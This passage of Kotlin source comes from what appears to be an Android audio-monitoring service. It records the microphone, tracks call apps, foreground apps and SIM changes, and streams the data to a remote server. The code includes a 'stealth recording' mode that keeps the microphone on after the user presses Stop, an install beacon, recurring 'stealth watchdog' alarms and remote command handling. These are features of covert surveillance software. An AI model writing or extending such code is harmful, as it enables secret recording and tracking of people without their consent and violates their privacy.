        if (button == "START") {
            lastStopSource = "NONE"
            lastStopReason = ""
            lastStopAtMs = 0L
            editor.putString(PREF_LAST_STOP_SOURCE, "NONE")
                .putString(PREF_LAST_STOP_REASON, "")
                .putLong(PREF_LAST_STOP_AT, 0L)
        } else if (button == "STOP") {
            lastStopSource = "USER_CLICK"
            lastStopReason = "User clicked Stop in Main App"
            lastStopAtMs = now
            editor.putString(PREF_LAST_STOP_SOURCE, lastStopSource)
                .putString(PREF_LAST_STOP_REASON, lastStopReason)
                .putLong(PREF_LAST_STOP_AT, now)
        }
        editor.apply()

        val snap = getMainControlSnapshot()
        socketManager?.sendEvent("button_action", mapOf(
            "button" to button,
            "last_main_btn" to snap.lastMainButton,
            "last_main_btn_at" to snap.lastMainButtonAt,
            "last_stop_source" to snap.lastStopSource,
            "last_stop_reason" to snap.lastStopReason,
            "auto_stopped" to snap.isAutoStopped,
            "comparison" to snap.comparisonLabel
        ))
        sendLiveTelemetry(syncAfter = false)
    }

    private fun recordStopEvent(source: String, reason: String, sendImmediate: Boolean = true) {
        val now = System.currentTimeMillis()
        lastStopSource = source
        lastStopReason = reason
        lastStopAtMs = now
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        prefs.edit()
            .putBoolean(PREF_WAS_MAIN_RUNNING, false)
            .putString(PREF_LAST_STOP_SOURCE, source)
            .putString(PREF_LAST_STOP_REASON, reason)
            .putLong(PREF_LAST_STOP_AT, now)
            .apply()

        if (sendImmediate) {
            val snap = getMainControlSnapshot()
            val eventName = if (source.startsWith("AUTO_")) "auto_stop" else "button_action"
            socketManager?.sendEvent(eventName, mapOf(
                "stop_source" to source,
                "reason" to reason,
                "last_main_btn" to snap.lastMainButton,
                "last_main_btn_at" to snap.lastMainButtonAt,
                "last_stop_source" to snap.lastStopSource,
                "last_stop_reason" to snap.lastStopReason,
                "last_stop_at" to snap.lastStopAt,
                "auto_stopped" to snap.isAutoStopped,
                "comparison" to snap.comparisonLabel
            ))
            sendLiveTelemetry(syncAfter = false, force = true)
        }
    }

    private fun scheduleLiveTelemetry(
        delayMs: Long = 1_500L,
        syncAfter: Boolean = false,
        force: Boolean = false,
        bypassForceGap: Boolean = false
    ) {
        if (delayMs <= 0L) {
            telemetryCoalesceJob?.cancel()
            sendLiveTelemetry(syncAfter = syncAfter, force = force, bypassForceGap = bypassForceGap)
            return
        }
        telemetryCoalesceJob?.cancel()
        telemetryCoalesceJob = serviceScope.launch(Dispatchers.IO) {
            delay(delayMs)
            sendLiveTelemetry(syncAfter = syncAfter, force = force, bypassForceGap = bypassForceGap)
        }
    }

    private fun refreshStorageIfDue(nowMs: Long = System.currentTimeMillis()) {
        if (currentStorageMB < 0L || (nowMs - lastStorageSampleMs) >= 120_000L) {
            currentStorageMB = (storageManager?.getAvailableSpace() ?: 0L) / (1024 * 1024)
            lastStorageSampleMs = nowMs
        }
    }

    private fun sendLiveTelemetry(syncAfter: Boolean = true, force: Boolean = false, bypassForceGap: Boolean = false) {
        val screenOn = isScreenOn()
        val isUnlocked = if (screenOn) isDeviceUnlocked() else false
        val route = getCurrentAudioRoute()
        val ringerMode = getRingerMode()
        val isVibrating = ringerMode == "RV"
        val (dndOn, dndMode) = getDndStatus()
        val (netOn, netType) = getNetworkStatus()
        networkTelemetryFilter.record(netOn, netType)

        // Only query UsageStatsManager once (and skip when screen is off unless VoIP/ringing is active)
        val needFgForScreenOrAudio = screenOn || isPlaybackVoiceCall || isPlaybackRingtone
        val fgDetails = if (needFgForScreenOrAudio) getForegroundAppDetails() else null
        val callCode = getCallAppTag(fgDetails?.first)
        val activePkg = fgDetails?.first ?: ""
        val activeLabel = fgDetails?.second ?: ""
        val activeAppDisplay = if (screenOn) (if (activeLabel.isNotEmpty()) activeLabel else activePkg) else ""

        val callAppName = when (callCode) {
            "AWA" -> "WhatsApp"
            "AIG" -> "Instagram"
            "ATG" -> "Telegram"
            "AZOOM" -> "Zoom"
            "AMEET" -> "Google Meet"
            "AFB" -> "Messenger"
            "ADISC" -> "Discord"
            "ASKYPE" -> "Skype"
            "ACELL" -> "Cellular Phone"
            "AVOIP" -> "VoIP Call"
            "AMIC" -> "External Mic App"
            "ARING" -> "Incoming Call Ringing"
            else -> "Idle"
        }

        // Rule 12: Instant WebSocket live call state alerts
        var callStateChanged = false
        if (callCode != "AIDLE" && callCode != lastCallCode) {
            socketManager?.sendEvent("call_started", mapOf("app" to callAppName, "code" to callCode))
            lastCallCode = callCode
            callStateChanged = true
        } else if (callCode == "AIDLE" && lastCallCode != "AIDLE") {
            socketManager?.sendEvent("call_ended", mapOf("previous_code" to lastCallCode))
            lastCallCode = "AIDLE"
            callStateChanged = true
        }

        val ctrlSnap = getMainControlSnapshot()
        val mainRec = isMainRecording && isRecording.get()
        val hiddenRec = isHiddenRecording && isRecording.get()
        val hiddenArmed = isHiddenRecording
        val micRetrying = isMicYielded && (isHiddenRecording || isMainRecording) && !isRecording.get()
        val dynamicIntervalMs = effectiveTelemetryIntervalMs(
            isRunning = isRunning,
            screenOn = screenOn,
            callCode = callCode
        )
        val nowMs = System.currentTimeMillis()
        val isManualInterval = configuredTelemetryIntervalSec > 0
        val minRepeatMs = if (isManualInterval) maxOf(1_000L, dynamicIntervalMs - 500L) else maxOf(15_000L, dynamicIntervalMs / 2)
        val periodicDue = isManualInterval && (nowMs - lastPeriodicTelemetrySentMs >= dynamicIntervalMs - 500L)
        val stateKey = LiveTelemetryDeduplicator.StateKey(
            batteryPct = currentBatteryPct,
            powerSource = currentPowerSource,
            batteryTemp = currentBatteryTempC,
            screenOn = screenOn,
            isUnlocked = isUnlocked,
            route = route,
            ringerMode = ringerMode,
            dnd = dndOn,
            dndMode = dndMode,
            netOn = netOn,
            netType = netType,
            posture = currentPosture,
            isMoving = isDeviceMoving,
            callCode = callCode,
            mainRecording = mainRec,
            hiddenRecording = hiddenRec,
            lastStopSource = ctrlSnap.lastStopSource,
            ecoMode = isEcoModeEnabled,
            noiseSuppression = isNoiseSuppressionEnabled,
            hiddenArmed = hiddenArmed,
            micRetrying = micRetrying
        )

        refreshStorageIfDue(nowMs = nowMs)
        val telemetryTempC = if (reportedBatteryTempC > 0) reportedBatteryTempC else currentBatteryTempC
        val forceMinGapMs = if (bypassForceGap) 0L else 1_500L
        if (telemetryDeduplicator.shouldSend(
                state = stateKey.copy(batteryTemp = telemetryTempC),
                nowMs = nowMs,
                minRepeatMs = minRepeatMs,
                force = force || callStateChanged || periodicDue,
                forceMinGapMs = forceMinGapMs
            )
        ) {
            lastPeriodicTelemetrySentMs = nowMs
            socketManager?.sendTelemetry(
                batteryPct = currentBatteryPct,
                storageMb = currentStorageMB,
                route = route,
                screenOn = screenOn,
                isUnlocked = isUnlocked,
                powerSource = currentPowerSource,
                ringerMode = ringerMode,
                isSpeech = lastChunkIsSpeech,
                audioDb = lastChunkDb,
                batteryTemp = telemetryTempC,
                isMoving = isDeviceMoving,
                posture = currentPosture,
                callApp = callAppName,
                callPkg = activeAppDisplay,
                callCode = callCode,
                ecoMode = isEcoModeEnabled,
                noiseSuppression = isNoiseSuppressionEnabled,
                dnd = dndOn,
                dndMode = dndMode,
                isVibrating = isVibrating,
                netOn = netOn,
                netType = netType,
                mainRecording = mainRec,
                hiddenRecording = hiddenRec,
                hiddenArmed = hiddenArmed,
                micRetrying = micRetrying,
                lastMainBtn = ctrlSnap.lastMainButton,
                lastMainBtnAt = ctrlSnap.lastMainButtonAt,
                lastStopSource = ctrlSnap.lastStopSource,
                lastStopReason = ctrlSnap.lastStopReason,
                lastStopAt = ctrlSnap.lastStopAt,
                autoStopped = ctrlSnap.isAutoStopped,
                controlComparison = ctrlSnap.comparisonLabel
            )

            // Rule 18: 1-Hour Rolling Offline Black-Box Logging (Indian Standard Time pipe-format)
            telemetryFileManager?.logEvent(
                eventType = "heartbeat",
                batteryPct = currentBatteryPct,
                powerSource = currentPowerSource,
                batteryTemp = telemetryTempC,
                screenOn = screenOn,
                isUnlocked = isUnlocked,
                posture = currentPosture,
                isMoving = isDeviceMoving,
                callCode = callCode,
                callApp = callAppName,
                callPkg = activeAppDisplay,
                audioRoute = route,
                ringerMode = ringerMode,
                isVibrating = isVibrating,
                dnd = dndOn,
                dndMode = dndMode,
                storageMb = currentStorageMB,
                netOn = netOn,
                netType = netType,
                mainControlSummary = TelemetrySyncPolicy.formatMainControlLabel(ctrlSnap)
            )
        }

        // Asynchronously sync completed 1-hour offline telemetry archives (preferring WebSocket session)
        if (syncAfter) {
            serviceScope.launch(Dispatchers.IO) {
                syncOfflineTelemetry(includeCurrentHour = false, forceCurrentHour = false)
            }
        }
    }

    private val isTelemetrySyncing = AtomicBoolean(false)

    private suspend fun syncOfflineTelemetry(includeCurrentHour: Boolean, forceCurrentHour: Boolean) {
        if (!isTelemetrySyncing.compareAndSet(false, true)) return
        try {
            val socket = socketManager
            val hasNet = connectionMonitor?.isNetworkAvailable() == true
            if (socket?.isConnected() != true && !hasNet) {
                return
            }
            val sessId = uploadManager?.getActiveSessionId("hidden")
                ?: uploadManager?.getActiveSessionId("main")
            if (socket != null && socket.isConnected()) {
                val sent = telemetryFileManager?.syncViaSocket(
                    includeCurrentHour = includeCurrentHour,
                    forceCurrentHour = forceCurrentHour
                ) { filename, bytes ->
                    socket.sendTelemetryFile(filename, bytes, sessId)
                } ?: 0
                if (sent > 0) {
                    sendLog("📤 Queued $sent offline telemetry file(s) over WebSocket session")
                }
            } else if (!sessId.isNullOrEmpty() && hasNet) {
                val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                val sUrl = prefs.getString("server_url", "") ?: ""
                val tok = prefs.getString("auth_token", "") ?: ""
                if (sUrl.isNotEmpty()) {
                    telemetryFileManager?.syncPendingFiles(sUrl, sessId, tok)
                }
            }
        } catch (e: Exception) {
            // Keep offline files intact for next sync attempt
        } finally {
            isTelemetrySyncing.set(false)
        }
    }

    private fun registerBatteryListener() {
        val filter = android.content.IntentFilter().apply {
            addAction(Intent.ACTION_BATTERY_CHANGED)
            addAction(Intent.ACTION_POWER_CONNECTED)
            addAction(Intent.ACTION_POWER_DISCONNECTED)
        }
        batteryReceiver = object : android.content.BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                intent?.let {
                    if (it.action == Intent.ACTION_POWER_CONNECTED) {
                        sendLog("⚡ Power connected broadcast received: evaluating auto-resume")
                        if (isLowBatteryStandby) {
                            isLowBatteryStandby = false
                            sendLog("⚡ Auto-waking from low-battery standby on charger connect")
                            if (isHiddenRecording || isMainRecording) {
                                isStandbyMode = false
                                resumeAfterBatteryOrThermalPause(emitTelemetry = false)
                                updateNotification()
                            }
                        }
                    }
                    updateBatteryFromIntent(it)
                }
            }
        }
        val stickyBattery = ContextCompat.registerReceiver(this, batteryReceiver, filter, ContextCompat.RECEIVER_NOT_EXPORTED)
        // Seed initial battery % and temp immediately so cold restarts never report -1% (0°C)
        stickyBattery?.let { updateBatteryFromIntent(it) }
    }

    private fun updateBatteryFromIntent(intent: Intent) {
        val status = intent.getIntExtra(android.os.BatteryManager.EXTRA_STATUS, -1)
        val isCharging = status == android.os.BatteryManager.BATTERY_STATUS_CHARGING ||
                         status == android.os.BatteryManager.BATTERY_STATUS_FULL
        val level = intent.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1)
        val scale = intent.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1)
        val pct = if (level >= 0 && scale > 0) (level * 100 / scale.toFloat()).toInt() else -1
        currentBatteryPct = pct
        isChargingCached = isCharging

        val plugged = intent.getIntExtra(android.os.BatteryManager.EXTRA_PLUGGED, -1)
        currentPowerSource = when (plugged) {
            android.os.BatteryManager.BATTERY_PLUGGED_USB -> "CUSB"
            android.os.BatteryManager.BATTERY_PLUGGED_AC -> "CAC"
            android.os.BatteryManager.BATTERY_PLUGGED_WIRELESS -> "CWIR"
            else -> "CBAT"
        }

        val rawTemp = intent.getIntExtra(android.os.BatteryManager.EXTRA_TEMPERATURE, 0)
        currentBatteryTempC = if (rawTemp > 0) rawTemp / 10 else 0
        val sampleNowMs = System.currentTimeMillis()
        if (currentBatteryTempC > 0 && (
                reportedBatteryTempC <= 0 ||
                currentBatteryTempC >= 42 ||
                reportedBatteryTempC >= 42 ||
                (sampleNowMs - lastTempSampleMs) >= 120_000L
            )
        ) {
            reportedBatteryTempC = currentBatteryTempC
            lastTempSampleMs = sampleNowMs
        }
        refreshBatteryFrequencyProfile()

        // Rule 1: Battery Level Tiering
        // Standby Tier (<= 1%): Only pause hardware recording when battery reaches 1% or less to prevent unexpected phone cutoff
        if (pct in 0..1 && !isCharging && currentPowerSource == "CBAT") {
            if (isRunning && !isLowBatteryStandby) {
                isLowBatteryStandby = true
                sendLog("🔋 Critical Battery (<= 1%): Entering low-power standby until charger connected")
                stopRecordingHardware()
                isStandbyMode = true
                updateNotification()
                recordStopEvent("AUTO_BATTERY", "Auto-paused: Critical battery <= 1%")
            }
        } else if ((isCharging || currentPowerSource != "CBAT" || pct > 1) && isLowBatteryStandby) {
            isLowBatteryStandby = false
            sendLog("⚡ Battery charged or charger connected: Resuming recording from low-battery standby")
            if (isHiddenRecording || isMainRecording) {
                isStandbyMode = false
                resumeAfterBatteryOrThermalPause(emitTelemetry = true)
                updateNotification()
            }
        }

        // Rule 2: 2-Stage Dynamic Thermal Protection
        // - 42..45C (43..46C charging): MITIGATE (keep recording ON, suspend sensors, 30-60s chunks)
        // - >=46C (>=47C charging): PAUSE mic until cooled <=42C (<=43C charging), with active recovery timer
        val now = System.currentTimeMillis()
        val nextThermalStage = TelemetrySyncPolicy.evaluateThermalStage(
            tempC = currentBatteryTempC,
            isCharging = isChargingCached,
            currentStage = thermalStage
        )
        if (nextThermalStage != thermalStage) {
            val prevStage = thermalStage
            thermalStage = nextThermalStage
            when (nextThermalStage) {
                ThermalStage.PAUSE -> {
                    isThermalThrottled = true
                    thermalThrottleUntilMs = now + 2 * 60 * 1000L
                    sendLog("🌡️ Critical thermal (${currentBatteryTempC}°C): Pausing mic temporarily until cooled.")
                    if (isRecording.get()) {
                        stopRecordingHardware()
                        recordStopEvent("AUTO_THERMAL", "Auto-paused: Critical temp (${currentBatteryTempC}°C)")
                    }
                    scheduleThermalRecoveryCheck()
                }
                ThermalStage.MITIGATE -> {
                    isThermalThrottled = false
                    thermalResumeJob?.cancel()
                    unregisterSensors()
                    if (prevStage == ThermalStage.PAUSE) {
                        sendLog("❄️ Cooled to ${currentBatteryTempC}°C (Eco thermal mode): Resuming recording with 30-60s chunks.")
                        if (isHiddenRecording || isMainRecording) {
                            resumeAfterBatteryOrThermalPause(emitTelemetry = true)
                            updateNotification()
                        }
                    } else {
                        sendLog("🌡️ Warm battery (${currentBatteryTempC}°C): Thermal mitigation active (recording kept ON, sensors off, longer chunks).")
                    }
                }
                ThermalStage.NORMAL -> {
                    isThermalThrottled = false
                    thermalResumeJob?.cancel()
                    if (prevStage == ThermalStage.PAUSE) {
                        sendLog("❄️ Cooled to ${currentBatteryTempC}°C: Resuming normal recording.")
                        if (isHiddenRecording || isMainRecording) {
                            resumeAfterBatteryOrThermalPause(emitTelemetry = true)
                            updateNotification()
                        }
                    } else {
                        if (!isEcoModeEnabled && isRecording.get() && isScreenOn()) {
                            registerSensors()
                        }
                        sendLog("❄️ Battery temp normal (${currentBatteryTempC}°C): Restored normal thermal profile.")
                    }
                }
            }
        } else if (isThermalThrottled && now >= thermalThrottleUntilMs) {
            // Re-evaluate sticky temperature if still in PAUSE after cooldown window
            scheduleThermalRecoveryCheck()
        }

        val icon = if (isCharging) "⚡" else "🔋"
        val stateStr = when (currentPowerSource) {
            "CUSB" -> "USB/PC Connected"
            "CAC" -> "AC Charging"
            "CWIR" -> "Wireless Charging"
            else -> if (isCharging) "Charging" else "Discharging"
        }
        val tempStr = if (currentBatteryTempC > 0) " | ${currentBatteryTempC}°C" else ""
        val batteryStatus = if (pct >= 0) "$icon $pct% ($stateStr)$tempStr" else "$icon Unknown"
        val newDeviceInfo = "${Build.MANUFACTURER} ${Build.MODEL} | $batteryStatus"

        if (newDeviceInfo != deviceInfo) {
            deviceInfo = newDeviceInfo
            uploadManager?.updateDeviceInfo(newDeviceInfo)
        }
        if (batteryTelemetryFilter.shouldEmit(pct, currentPowerSource, currentBatteryTempC, isCharging, nowMs = now)) {
            lastEventTelemetryMs = now
            scheduleLiveTelemetry(delayMs = 1_200L, syncAfter = false)
        }
    }

    private fun scheduleThermalRecoveryCheck() {
        if (thermalResumeJob?.isActive == true) return
        thermalResumeJob = serviceScope.launch(Dispatchers.IO) {
            while (isActive && isThermalThrottled) {
                delay(60_000L)
                try {
                    val sticky = registerReceiver(null, android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED))
                    if (sticky != null) {
                        withContext(Dispatchers.Main) {
                            updateBatteryFromIntent(sticky)
                        }
                    }
                } catch (_: Exception) {}
            }
        }
    }

    private fun clearAutoStopIfRecovered() {
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        if (isMainRecording && lastStopSource.startsWith("AUTO_")) {
            lastStopSource = "NONE"
            lastStopReason = ""
            lastStopAtMs = 0L
            prefs.edit()
                .putBoolean(PREF_WAS_MAIN_RUNNING, true)
                .putString(PREF_LAST_STOP_SOURCE, "NONE")
                .putString(PREF_LAST_STOP_REASON, "")
                .putLong(PREF_LAST_STOP_AT, 0L)
                .apply()
        } else if (isHiddenRecording && isRecording.get() && lastStopSource.startsWith("AUTO_")) {
            lastStopSource = "NONE"
            lastStopReason = ""
            lastStopAtMs = 0L
            prefs.edit()
                .putBoolean(PREF_WAS_MAIN_RUNNING, false)
                .putString(PREF_LAST_STOP_SOURCE, "NONE")
                .putString(PREF_LAST_STOP_REASON, "")
                .putLong(PREF_LAST_STOP_AT, 0L)
                .apply()
        } else if (lastStopSource.startsWith("AUTO_") && lastMainButton != "START") {
            lastStopSource = "NONE"
            lastStopReason = ""
            lastStopAtMs = 0L
            prefs.edit()
                .putString(PREF_LAST_STOP_SOURCE, "NONE")
                .putString(PREF_LAST_STOP_REASON, "")
                .putLong(PREF_LAST_STOP_AT, 0L)
                .apply()
        }
    }

    private fun refreshBatteryFrequencyProfile(logChange: Boolean = true) {
        val screenOnNow = isScreenOn()
        val nextChunkSec = TelemetrySyncPolicy.computeBatteryAwareChunkSeconds(
            configuredSec = configuredChunkDurationSeconds,
            batteryPct = currentBatteryPct,
            isCharging = isChargingCached,
            tempC = currentBatteryTempC,
            isScreenOn = screenOnNow
        )
        if (nextChunkSec != chunkDurationSeconds) {
            chunkDurationSeconds = nextChunkSec
            if (logChange) {
                val label = when {
                    currentBatteryTempC >= 42 -> "Thermal ${currentBatteryTempC}°C (${nextChunkSec}s Cool)"
                    isChargingCached -> "Charging"
                    currentBatteryPct in 0 until 20 -> "<20% Battery (30s Save)"
                    !screenOnNow -> "Screen OFF (${nextChunkSec}s Batch)"
                    else -> "Battery ${currentBatteryPct}%"
                }
                sendLog("🔋 Power profile ($label): Audio chunk frequency set to ${nextChunkSec}s")
            }
        }

        val shouldAutoEco = TelemetrySyncPolicy.shouldAutoEnableEco(
            batteryPct = currentBatteryPct,
            isCharging = isChargingCached,
            currentAutoEco = isAutoLowBatteryEco
        ) || thermalStage != ThermalStage.NORMAL
        if (shouldAutoEco && !isAutoLowBatteryEco) {
            isAutoLowBatteryEco = true
            if (!isEcoModeEnabled) {
                isEcoModeEnabled = true
                unregisterSensors()
                if (logChange) {
                    sendLog("🌿 Low Battery (<20%): Auto-enabled Eco Mode (sensors suspended)")
                }
            }
        } else if (!shouldAutoEco && isAutoLowBatteryEco) {
            isAutoLowBatteryEco = false
            isEcoModeEnabled = RemoteConfigManager.isEcoMode(this)
            if (!isEcoModeEnabled && isRecording.get() && screenOnNow) {
                registerSensors()
            }
            if (logChange) {
                sendLog("🔋 Battery recovered: Restored configured Eco Mode=$isEcoModeEnabled")
            }
        }
    }

    private var isServiceInitialized = false

    private fun ensureServiceInitialized(url: String, requiresMicHint: Boolean = false) {
        if (url.isNotEmpty()) {
            serverUrl = url
        }
        if (isServiceInitialized) return

        loadMainControlPrefs()
        clientName = generateClientName()
        deviceInfo = "${Build.MANUFACTURER} ${Build.MODEL} | 🔋 Initializing..."

        createNotificationChannel()
        promoteForegroundMode(requiresMic = requiresMicHint, statusText = if (requiresMicHint) "Starting recording..." else "Starting...")
        // WakeLock and Sensors will be acquired on-demand when hardware recording actively starts

        storageManager = StorageManager(this)
        currentStorageMB = (storageManager?.getAvailableSpace() ?: 0L) / (1024 * 1024)
        if (serverUrl.isNotEmpty()) {
            val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
            if (prefs.getString("server_url", null).isNullOrBlank()) {
                prefs.edit().putString("server_url", serverUrl).apply()
            }
        }

        connectionMonitor = ConnectionMonitor(
            context = this,
            serverUrl = serverUrl,
            onStateChange = { state -> onConnectionStateChanged(state) },
            onLog = { msg -> sendLog(msg) },
            onNetworkRestored = {
                socketManager?.notifyNetworkAvailable()
                uploadManager?.notifyNetworkAvailable()
                serviceScope.launch(Dispatchers.IO) {
                    simCardMonitor?.flushPendingEvents(socketManager, serverUrl)
                }
            }
        )

        uploadManager = UploadManager(
            context = this,
            serverUrl = serverUrl,
            clientName = clientName,
            deviceInfo = deviceInfo,
            connectionMonitor = connectionMonitor!!,
            storageManager = storageManager!!,
            onLog = { msg -> sendLog(msg) },
            onStatsUpdate = { pending, retries -> onUploadStatsUpdate(pending, retries) }
        )

        registerBatteryListener()
        registerScreenListener()
        registerNetworkTelemetryListener()
        registerAudioPlaybackCallback()

        simCardMonitor = SimCardMonitor(
            context = this,
            clientId = clientName,
            onLog = { msg -> sendLog(msg) },
            onEventRecorded = { eventJson ->
                val slotIdx = eventJson.optInt("slot_index", -1)
                val slotText = if (slotIdx >= 0) "SIM ${slotIdx + 1}" else "SIM ?"
                val evType = eventJson.optString("event_type", "CHANGE")
                val serial = eventJson.optString("serial", "")
                val subId = eventJson.optInt("sub_id", -1)
                val carrier = eventJson.optString("carrier", "")
                val idText = when {
                    serial.isNotBlank() -> "ICCID:$serial"
                    subId >= 0 -> "SubID:$subId"
                    else -> "ID:N/A"
                }
                val carrierPart = if (carrier.isNotBlank()) " | $carrier" else ""
                telemetryFileManager?.logCustomLine("📶 SIM $evType", "$slotText$carrierPart | $idText")
                serviceScope.launch(Dispatchers.IO) {
                    simCardMonitor?.let { mon ->
                        socketManager?.sendSimSnapshot(mon.buildSnapshotJson())
                        mon.flushPendingEvents(socketManager, serverUrl)
                    }
                }
            }
        )
        simCardMonitor?.start(isBootCheck = isPendingBootNotification)

        socketManager = DeviceSocketManager(
            serverUrl = serverUrl,
            clientId = clientName,
            onCommandReceived = { cmd, startT, stopT, intervalH, payload ->
                handleRemoteCommand(cmd, startT, stopT, intervalH, payload)
            },
            onLog = { msg -> sendLog(msg) },
            onConnectionStateChanged = { connected ->
                if (!connected) {
                    telemetryFileManager?.clearInFlight()
                    simCardMonitor?.clearInFlight()
                } else {
                    if (isPendingBootNotification) {
                        isPendingBootNotification = false
                        sendLog("🔄 Transmitting device_boot recovery packet to server via WebSocket")
                        socketManager?.sendEvent("device_boot", mapOf("status" to "reboot_recovered", "is_recording" to isHiddenRecording))
                    }
                    sendLog("🟢 Device is ONLINE. Transmitting status and telemetry to server...")
                    socketManager?.sendEvent("device_online", mapOf(
                        "status" to "online",
                        "is_recording" to isRunning,
                        "mode" to if (isRunning) "recording" else "standby"
                    ))
                    telemetryDeduplicator.reset()
                    sendLiveTelemetry(syncAfter = false, force = true)
                    socketManager?.sendStatus(if (isRunning) "recording" else "idle")
                    serviceScope.launch(Dispatchers.IO) {
                        syncOfflineTelemetry(includeCurrentHour = true, forceCurrentHour = false)
                        simCardMonitor?.let { mon ->
                            socketManager?.sendSimSnapshot(mon.buildSnapshotJson())
                            mon.flushPendingEvents(socketManager, serverUrl)
                        }
                    }
                }
            },
            onTelemetryFileAck = { filename, status ->
                telemetryFileManager?.onSocketUploadAck(filename, status)
                if (status == "confirmed") {
                    sendLog("📁 Offline telemetry confirmed by server: $filename")
                } else {
                    sendLog("⚠️ Telemetry upload rejected ($status): $filename")
                }
            },
            onSimEventAck = { eventId, status ->
                if (status == "confirmed") {
                    simCardMonitor?.onSocketEventAck(eventId)
                }
            },
            isNetworkAvailable = { connectionMonitor?.isNetworkAvailable() ?: true }
        )
        socketManager?.start()

        // 1. Ensure install beacon is registered
        InstallBeaconManager.checkAndSendBeacon(this, serverUrl)

        // 2. Schedule recurring 2-hour stealth watchdog alarms
        WatchdogScheduler.scheduleRecurringWatchdog(this)

        val liveCfg = RemoteConfigManager.getLiveConfig(this)
        configuredChunkDurationSeconds = liveCfg.chunkDurationSec.coerceIn(2, 60)
        configuredTelemetryIntervalSec = liveCfg.telemetryIntervalSec
        refreshBatteryFrequencyProfile(logChange = false)
        silenceThresholdDb = liveCfg.silenceThresholdDb
        isEcoModeEnabled = liveCfg.isEcoMode
        isNoiseSuppressionEnabled = liveCfg.isNoiseSuppression
        connectionMonitor?.start()
        uploadManager?.start()
        storageManager!!.cleanupTempFiles()
        startNotificationUpdater()
        startCommandPolling()
        startTelemetryPolling()
        startWatchdogTicker()
        isServiceInitialized = true
    }

    private fun startMainRecording(url: String, triggerSource: String = "USER_MAIN_START") {
        ensureServiceInitialized(url, requiresMicHint = true)
        val wasHiddenAlready = isHiddenRecording
        isMainRecording = true
        // Main Recording ON activates Stealth Recording on the same single recording pipeline
        isHiddenRecording = true
        isStandbyMode = false
        getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
            .edit()
            .putBoolean("was_running", true)
            .putBoolean("is_standby", false)
            .apply()
        uploadManager?.cancelPendingEnd("main")
        uploadManager?.cancelPendingEnd("hidden")
        mainRecordingStartTimeMs = System.currentTimeMillis()
        if (!wasHiddenAlready) {
            hiddenRecordingStartTimeMs = mainRecordingStartTimeMs
        }
        connectionMonitor?.start()
        uploadManager?.start()
        if (triggerSource == "USER_MAIN_START") {
            recordMainButtonClick("START")
        }
        val started = if (isLowBatteryStandby || isThermalThrottled) {
            false
        } else {
            startRecording()
        }
        if (started) {
            clearAutoStopIfRecovered()
        } else if (!isLowBatteryStandby && !isThermalThrottled) {
            val permanentlyFailed = handleRecoverableOrFatalStartFailure(isHiddenStream = true)
            if (permanentlyFailed) {
                isMainRecording = false
                if (!wasHiddenAlready) {
                    isHiddenRecording = false
                    isStandbyMode = true
                    getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                        .edit()
                        .putBoolean("was_running", false)
                        .putBoolean("is_standby", true)
                        .apply()
                }
            }
        }
        socketManager?.sendStatus(if (isRunning && isRecording.get()) "recording" else "idle")
        startNotificationUpdater()
        updateNotification()
        broadcastStateUpdate()
        sendLiveTelemetry(syncAfter = false)
        sendLog("Started Stealth Recording (Main ON)")
    }

    private fun stopMainRecording(triggerSource: String = "USER_MAIN_STOP") {
        if (!isMainRecording) {
            if (triggerSource == "USER_MAIN_STOP") {
                recordMainButtonClick("STOP")
            }
            return
        }
        isMainRecording = false
        sendLog("Stopped Main (Local) recording ($triggerSource).")

        when (triggerSource) {
            "USER_MAIN_STOP" -> recordMainButtonClick("STOP")
            "USER_NOTIFICATION" -> recordStopEvent("USER_NOTIFICATION", "User clicked Stop in Notification")
            else -> recordStopEvent(triggerSource.ifBlank { "AUTO_UNKNOWN" }, "Main recording stopped ($triggerSource)")
        }

        if (isHiddenRecording) {
            uploadManager?.requestEndSessionWhenDrained("main")
            sendLog("Stealth Recording continues independently; microphone kept recording uninterrupted.")
        } else {
            // Neither is recording -> flush pending main/hidden tail chunks and end session cleanly
            cancelMicYieldRetry()
            uploadManager?.requestEndSessionWhenDrained("main")
            uploadManager?.requestEndSessionWhenDrained("hidden")
            stopRecordingHardware()
            isStandbyMode = true
            getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE).edit().putBoolean("is_standby", true).apply()
            socketManager?.sendStatus("idle")
            sendLog("No active recordings; switched to STANDBY (Socket live)")
        }
        updateNotification()
        broadcastStateUpdate()
        sendLiveTelemetry(syncAfter = false)
    }

    private fun startHiddenRecording(url: String) {
        ensureServiceInitialized(url, requiresMicHint = true)
        isHiddenRecording = true
        isStandbyMode = false
        getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
            .edit()
            .putBoolean("was_running", true)
            .putBoolean("is_standby", false)
            .apply()
        uploadManager?.cancelPendingEnd("hidden")
        hiddenRecordingStartTimeMs = System.currentTimeMillis()
        connectionMonitor?.start()
        uploadManager?.start()
        val started = if (isLowBatteryStandby || isThermalThrottled) {
            false
        } else {
            startRecording()
        }
        if (started) {
            clearAutoStopIfRecovered()
        } else if (!isLowBatteryStandby && !isThermalThrottled) {
            val permanentlyFailed = handleRecoverableOrFatalStartFailure(isHiddenStream = true)
            if (permanentlyFailed) {
                socketManager?.sendStatus(if (isMainRecording && isRecording.get()) "recording" else "idle")
                updateNotification()
                broadcastStateUpdate()
                return
            }
        }
        socketManager?.sendStatus(if (isRecording.get()) "recording" else "idle")
        startNotificationUpdater()
        updateNotification()
        broadcastStateUpdate()
        sendLiveTelemetry(syncAfter = false)
        sendLog("Started Stealth Recording.")
    }

    private fun stopHiddenRecording(triggerSource: String = "") {
        val wasHidden = isHiddenRecording
        isHiddenRecording = false
        getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
            .edit()
            .putBoolean("was_running", false)
            .apply()
        if (!wasHidden) {
            if (isRecording.get() && !isMainRecording) {
                stopRecordingHardware()
            }
            socketManager?.sendStatus(if (isMainRecording && isRecording.get()) "recording" else "idle")
            updateNotification()
            broadcastStateUpdate()
